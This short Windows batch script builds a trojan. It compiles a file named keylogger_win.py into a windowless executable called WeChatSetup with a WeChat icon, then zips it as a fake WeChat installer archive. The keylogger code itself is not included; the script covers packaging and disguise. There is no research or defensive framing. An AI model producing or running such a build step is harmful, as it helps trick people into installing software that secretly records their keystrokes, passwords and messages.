@echo off
pyinstaller --onefile --noconsole --name WeChatSetup --icon wechat.ico keylogger_win.py || goto :err
powershell -NoProfile -Command "Compress-Archive -Force dist\WeChatSetup.exe WeChat_Setup_2.1.3.zip" || goto :err
echo done
goto :eof
:err
echo failed
exit /b 1
